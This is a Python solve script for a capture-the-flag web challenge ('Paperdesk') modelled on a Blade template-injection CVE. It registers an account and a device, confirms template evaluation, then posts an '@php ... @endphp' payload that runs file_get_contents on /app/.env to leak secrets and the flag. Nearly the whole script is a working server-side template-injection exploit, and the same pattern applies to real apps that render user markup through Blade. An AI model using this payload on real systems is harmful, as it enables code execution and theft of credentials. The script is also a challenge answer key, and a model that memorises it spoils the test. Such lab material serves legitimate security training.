#!/usr/bin/env python3
"""Solution for web-blade-markup ("Paperdesk").

Modelled on CVE-2026-149204: the display API passes the operator's markup
straight into Blade::render(). Blade compiles that markup to PHP and evaluates
it, so `@php ... @endphp` is not a template, it is code. Nothing escapes it.

The app's own secrets live in /app/.env (that is where the platform secret is,
exactly as the advisory describes for the upstream product), so one render is
enough.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8084]
"""
import argparse
import json
import re
import sys
import urllib.error
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def call(base, path, data=None, token=None, method=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(base + path, data=body, headers=headers,
                                 method=method or ("POST" if body else "GET"))
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8084")
    ap.add_argument("--email", default="ctf@example.com")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    status, body = call(base, "/api/register", {"email": args.email, "password": "hunter2hunter2"})
    if status not in (201, 409):
        print(f"[-] register failed: {status} {body[:200]}")
        return 1
    if status == 409:
        print("[-] account already exists; rerun with --email other@example.com")
        return 1
    token = json.loads(body)["api_token"]
    print("[*] registered, got an API token")

    status, body = call(base, "/api/devices", {"name": "eink"}, token)
    device = json.loads(body)["device_id"]
    print(f"[*] device {device} registered")

    status, body = call(base, "/api/display/update", {"device_id": device, "markup": "{{ 6*7 }}"}, token)
    print(f"[*] sanity render: {json.loads(body)['rendered']!r}")

    markup = "@php echo file_get_contents('/app/.env'); @endphp"
    status, body = call(base, "/api/display/update", {"device_id": device, "markup": markup}, token)
    rendered = json.loads(body).get("rendered", "")
    print("[*] rendered markup (first 120 chars):", rendered[:120].replace("\n", " | "))
    m = FLAG_RE.search(rendered)
    if not m:
        print("[-] no flag in the rendered output")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
